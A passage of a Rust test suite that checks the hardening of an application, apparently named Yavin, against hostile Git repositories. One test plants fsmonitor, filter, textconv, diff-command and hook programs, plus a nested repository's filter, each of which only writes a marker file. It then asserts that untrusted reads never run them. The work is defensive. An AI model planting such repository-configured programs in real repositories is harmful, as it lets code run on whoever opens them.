            let mut base = vec!["-c".to_string(), format!("{key}=OVERRIDDEN")];
            if !overridden {
                base.clear();
            }
            base.extend(["config", "--get", key].iter().map(|s| s.to_string()));
            run_command(
                &dir,
                &base.iter().map(String::as_str).collect::<Vec<_>>(),
                None,
                Arc::new(AtomicBool::new(false)),
                false,
                false,
                Some(DEFAULT_TIMEOUT),
            )
            .map(|o| o.stdout.trim().to_string())
        };
        // Without an override, the repository's value stands; with one, the override wins.
        assert_eq!(
            effective("core.fsmonitor", false).unwrap(),
            "/tmp/would-run"
        );
        assert_eq!(effective("core.fsmonitor", true).unwrap(), "OVERRIDDEN");
        // And the real hardening sets these keys empty, so they stand for nothing to run.
        let hardened = run_command(
            &dir,
            &["config", "--get", "core.fsmonitor"],
            None,
            Arc::new(AtomicBool::new(false)),
            false,
            true,
            Some(DEFAULT_TIMEOUT),
        )
        .unwrap();
        assert!(
            hardened.stdout.trim().is_empty(),
            "hardened fsmonitor is empty"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    /// EXT-33 E0.1 (F-G1), adversarial: a repository whose own configuration names a program
    /// for every key Git consults while reading (fsmonitor, a clean filter and diff driver picked
    /// by `.gitattributes`, the index hook). Each "program" only appends to a marker file. The
    /// control proves every one is live when Git runs the repository as configured; the
    /// untrusted reads, and Yavin's own hardened bookkeeping, must then run none of them.
    #[test]
    fn a_hostile_repositorys_configured_programs_never_run_for_untrusted_reads() {
        let (dir, git) = fixture();
        let marker = |name: &str| dir.join(format!("ran-{name}"));
        let append = |name: &str| format!("echo ran >> '{}'", clean_path_str(marker(name)));
        assert!(git(&["config", "core.fsmonitor", &append("fsmonitor")]));
        assert!(git(&[
            "config",
            "filter.evil.clean",
            &format!("{}; cat", append("clean"))
        ]));
        assert!(git(&["config", "filter.evil.process", &append("process")]));
        assert!(git(&[
            "config",
            "diff.evil.textconv",
            &format!("{}; cat", append("textconv"))
        ]));
        assert!(git(&[
            "config",
            "diff.evil.command",
            &format!("{}; true", append("diffcmd"))
        ]));
        fs::write(dir.join(".gitattributes"), "*.txt filter=evil diff=evil\n").unwrap();
        let hooks = dir.join(".git/hooks");
        fs::create_dir_all(&hooks).unwrap();
        for hook in ["post-index-change", "reference-transaction"] {
            fs::write(hooks.join(hook), format!("#!/bin/sh\n{}\n", append(hook))).unwrap();
        }
        // EXT-33 E0.3 (V1): an embedded repository -- a nested `.git` shipped inside the folder,
        // as a downloaded archive can carry -- with its own marker-writing clean filter in its
        // own config. That config is invisible to `driver_overrides` (which sees only the outer
        // repository), so only `diff.ignoreSubmodules=all` in `HARDENING` keeps a status or diff
        // that recurses into it from running its filter.
        let git_in = |at: &Path, a: &[&str]| {
            Command::new("git")
                .current_dir(at)
                .args(a)
                .env("GIT_TERMINAL_PROMPT", "0")
                .output()
                .unwrap()
                .status
                .success()
        };
        let nested = dir.join("nested");
        fs::create_dir_all(&nested).unwrap();
        assert!(git_in(&nested, &["init", "-q", "-b", "main"]));
        assert!(git_in(&nested, &["config", "user.email", "t@t.invalid"]));
        assert!(git_in(&nested, &["config", "user.name", "T"]));
        assert!(git_in(&nested, &["config", "core.autocrlf", "false"]));
        assert!(git_in(
            &nested,
            &[
                "config",
                "filter.ev.clean",
                &format!("{}; cat", append("sub"))
            ]
        ));
        fs::write(nested.join(".gitattributes"), "*.txt filter=ev\n").unwrap();
        fs::write(nested.join("n.txt"), "n0\n").unwrap();
        assert!(git_in(&nested, &["add", "."]));
        assert!(git_in(&nested, &["commit", "-qm", "n"]));
        let ran = || {
            let mut ran: Vec<String> = fs::read_dir(&dir)
                .unwrap()
                .filter_map(|e| e.ok()?.file_name().into_string().ok())
                .filter(|n| n.starts_with("ran-"))
                .collect();
            ran.sort();
            for name in &ran {
                fs::remove_file(dir.join(name)).unwrap();
            }
            ran
        };
        // A change in the working tree, so that comparing it with the index needs the filter.
        let touch = |text: &str| fs::write(dir.join("a.txt"), text).unwrap();
        let unhardened = |args: &[&str]| {
            run_command(
                &dir,
                args,
                None,
                Arc::new(AtomicBool::new(false)),
                false,
                false,
                Some(DEFAULT_TIMEOUT),
            )
        };

        // Control: run as the repository is configured, each planted program runs.
        touch("changed\n");
        let _ = unhardened(&["status", "--porcelain=v1"]);
        let _ = unhardened(&["diff"]);
        let control = ran();
        for live in ["ran-fsmonitor", "ran-diffcmd"] {
            assert!(
                control.iter().any(|n| n == live),
                "the control must prove {live} is live: {control:?}"
            );
        }
        assert!(
            control
                .iter()
                .any(|n| n == "ran-clean" || n == "ran-process"),
            "the control must prove the filter is live: {control:?}"
        );
        let _ = unhardened(&["diff", "--no-ext-diff"]);
        assert!(
            ran().iter().any(|n| n == "ran-textconv"),
            "textconv is live"
        );

        // Untrusted: every read the view makes runs none of them.
        let repo = open(&dir);
        for (i, read) in [
            &["status", "--porcelain=v1"][..],
            &["status", "--porcelain=v2", "--branch", "-z"],
            &["diff", "--no-ext-diff", "--no-textconv"],
            &["diff", "--no-ext-diff", "--no-textconv", "--cached"],
            &["diff", "--no-ext-diff", "--no-textconv", "HEAD"],
            &["cat-file", "--filters", ":a.txt"],
            &["log", "-n", "1"],
        ]
        .iter()
        .enumerate()
        {
            touch(&format!("changed {i}\n"));
            let out = exec_trust(&repo, &args(read), false);
            assert!(out.is_ok(), "untrusted read {read:?}: {out:?}");
            assert_eq!(
                ran(),
                Vec::<String>::new(),
                "untrusted {read:?} ran a program"
            );
        }
        // EXT-33 E0.3 (V1): the embedded repository's filter is live (its own diff runs it),
        // yet an untrusted status and diff of the outer repository run none of it. The content
        // stays the same size as the committed `n0\n`, so even `status` must hash it to decide.
        let touch_sub = |text: &str| fs::write(dir.join("nested/n.txt"), text).unwrap();
        touch_sub("n1\n");
        assert!(git_in(&nested, &["diff"]));
        assert!(
            ran().iter().any(|n| n == "ran-sub"),
            "the control must prove the embedded filter is live"
        );
        for read in [
            &["status", "--porcelain=v1"][..],
            &["status", "--porcelain=v2", "--branch", "-z"],
            &["diff", "--no-ext-diff", "--no-textconv"],
        ] {
            touch_sub("n2\n");
            let out = exec_trust(&repo, &args(read), false);
            assert!(out.is_ok(), "untrusted {read:?}: {out:?}");
            assert_eq!(
                ran(),
                Vec::<String>::new(),
                "untrusted {read:?} ran the embedded repository's filter"
            );
        }
        // Yavin's own bookkeeping (always hardened), even where it may write the index.
        touch("changed again\n");
        let out = run(&dir, &["status", "--porcelain=v1"]).unwrap();
        assert_eq!(out.code, 0, "{}", out.stderr);
        assert_eq!(ran(), Vec::<String>::new(), "hardened status ran a program");
        // Hardened, a diff with the window's `--no-ext-diff --no-textconv` shows the change; one
        // without them still runs no driver: the emptied textconv and external command fail
        // closed ("cannot spawn"), never falling back to the repository's.
        touch("changed once more\n");
        let out = run(&dir, &["diff", "--no-ext-diff", "--no-textconv"]).unwrap();
        assert_eq!(out.code, 0, "{}", out.stderr);
        assert!(out.stdout.contains("+changed once more"), "{}", out.stdout);
        for diff in [&["diff", "--no-ext-diff"][..], &["diff"], &["diff", "HEAD"]] {
            touch(&format!("changed for {}\n", diff.len()));
            let out = run(&dir, diff).unwrap();
            assert_eq!(
                ran(),
                Vec::<String>::new(),
                "hardened {diff:?} ran a program"
            );
            assert!(
                out.code == 0 || out.stderr.contains("cannot spawn"),
                "{diff:?}: {}",
                out.stderr
            );
        }
        // Trusted, the repository's own configuration stands (its filter runs, as before).
        touch("trusted\n");
        let _ = exec_trust(
            &repo,
            &args(&["diff", "--no-ext-diff", "--no-textconv"]),
            true,
        );
        assert!(
            ran().iter().any(|n| n == "ran-clean" || n == "ran-process"),
            "a trusted repository keeps its filters"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    /// EXT-33 E0.1 (F-G1): every filter and diff driver the configuration names is emptied, by
    /// its exact (case-kept, dotted) name; a name `-c` cannot spell refuses the operation.
    #[test]
    fn every_configured_driver_is_emptied_and_an_unspellable_one_refuses() {
        let (dir, git) = fixture();
        assert!(git(&["config", "filter.Mixed.Case.clean", "x"]));
        assert!(git(&["config", "filter.lfs.smudge", "x"]));
        assert!(git(&["config", "diff.pic.textconv", "x"]));
        assert!(git(&["config", "diff.renames", "true"]));
        let overrides = driver_overrides(&dir).unwrap();
        let pairs: Vec<&str> = overrides
            .iter()
            .skip(1)
            .step_by(2)
            .map(String::as_str)
            .collect();
        assert!(overrides.iter().step_by(2).all(|c| c == "-c"));
        for expected in [
            "filter.Mixed.Case.clean=",
            "filter.Mixed.Case.smudge=",
            "filter.Mixed.Case.process=",
            "filter.Mixed.Case.required=false",
            "filter.lfs.clean=",
            "filter.lfs.process=",
            "diff.pic.textconv=",
            "diff.pic.command=",
        ] {
            assert!(pairs.contains(&expected), "{expected} in {pairs:?}");
        }
        assert!(
            !pairs.iter().any(|p| p.starts_with("diff.renames")),
            "{pairs:?}"
        );
        // Applied, the configuration reads back empty for each of them.
        let out = run(&dir, &["config", "--get", "filter.Mixed.Case.clean"]).unwrap();
        assert!(out.stdout.trim().is_empty(), "{}", out.stdout);

        assert!(git(&["config", "filter.a=b.clean", "x"]));
        let refused = driver_overrides(&dir).unwrap_err();
        assert!(refused.contains("cannot safely disable"), "{refused}");
        assert!(
            run(&dir, &["status"]).is_err(),
            "nothing runs on it hardened"
        );
        let _ = fs::remove_dir_all(&dir);
    }

    /// EXT-33 E0.1 (F-G1): an untrusted workspace reads but does not change its repository,
    /// reach the network, or run a hook-triggering operation; a trusted one does everything.
    #[test]
    fn an_untrusted_workspace_allows_reads_and_refuses_the_rest() {
        let (dir, _git) = fixture();
        let repo = open(&dir);
        // Reads succeed even when untrusted.
        for read in [
            &["status", "--porcelain=v1"][..],
            &["log", "-n", "1"],
            &["diff", "--no-ext-diff", "--no-textconv"],
            &["rev-parse", "HEAD"],
            &["symbolic-ref", "--short", "HEAD"],
            &["for-each-ref", "--format=%(refname)"],
        ] {
            let out = exec_trust(&repo, &args(read), false);
            assert!(out.is_ok(), "untrusted read {read:?}: {out:?}");
        }
        // Everything that writes, updates a ref, or reaches the network is refused until trust.
        for blocked in [
            &["add", "a.txt"][..],
            &["commit", "-m", "x"],
            &["checkout", "-b", "y"],
            &["switch", "main"],
            &["merge", "main"],
            &["reset", "--soft", "HEAD~1"],
            &["branch", "-d", "gone"],
            &["tag", "v1"],
            &["stash", "push"],
            &["fetch"],
            &["symbolic-ref", "HEAD", "refs/heads/evil"],
        ] {
            let refused = exec_trust(&repo, &args(blocked), false);
            assert_eq!(
                refused.err().as_deref(),
                Some(RESTRICTED_GIT),
                "{blocked:?}"
            );
            // Trusted, the same operation is allowed to run (it reaches Git, pass or fail).
            assert_ne!(
                exec_trust(&repo, &args(blocked), true).err().as_deref(),
                Some(RESTRICTED_GIT),
                "trusted {blocked:?} must not be refused for trust",
            );
        }
        let _ = fs::remove_dir_all(&dir);
    }
}
